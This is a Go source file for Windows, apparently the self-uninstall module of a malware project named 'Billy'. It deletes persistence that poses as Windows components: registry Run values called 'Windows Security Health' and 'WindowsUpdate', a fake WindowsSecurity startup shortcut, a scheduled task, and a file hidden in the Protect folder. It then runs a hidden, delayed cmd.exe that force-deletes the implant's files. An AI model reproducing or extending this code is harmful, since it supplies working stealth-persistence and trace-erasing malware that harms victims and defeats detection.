//go:build windows
// +build windows

package uninstaller

import (
	"Billy/domain/constants"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

type windowsUninstaller struct{}

func newUninstaller() Uninstaller {
	return &windowsUninstaller{}
}

func (u *windowsUninstaller) Uninstall() error {
	runKeys := []string{
		`Software\Microsoft\Windows\CurrentVersion\Run`,
		`Software\Microsoft\Windows\CurrentVersion\RunOnce`,
	}
	for _, keyPath := range runKeys {
		if key, err := registry.OpenKey(registry.CURRENT_USER, keyPath, registry.SET_VALUE); err == nil {
			key.DeleteValue("Windows Security Health")
			key.DeleteValue("WindowsUpdate")
			key.Close()
		}
	}

	startupDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
	os.Remove(filepath.Join(startupDir, "WindowsSecurity.lnk"))

	exec.Command("schtasks", "/delete", "/tn", "WindowsSecurityHealth", "/f").Run()

	backupPath := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Protect", constants.PersistenceName_Windows)
	os.Remove(backupPath)

	delCmd := fmt.Sprintf("ping 127.0.0.1 -n 3 > nul & del /F /Q \"%s\" & rmdir /Q \"%s\"",
		constants.HiddenPath_Windows, constants.PersistenceDir_Windows)

	cmd := exec.Command("cmd.exe", "/C", delCmd)
	cmd.SysProcAttr = &windows.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NEW_PROCESS_GROUP,
	}
	cmd.Start()

	return nil
}
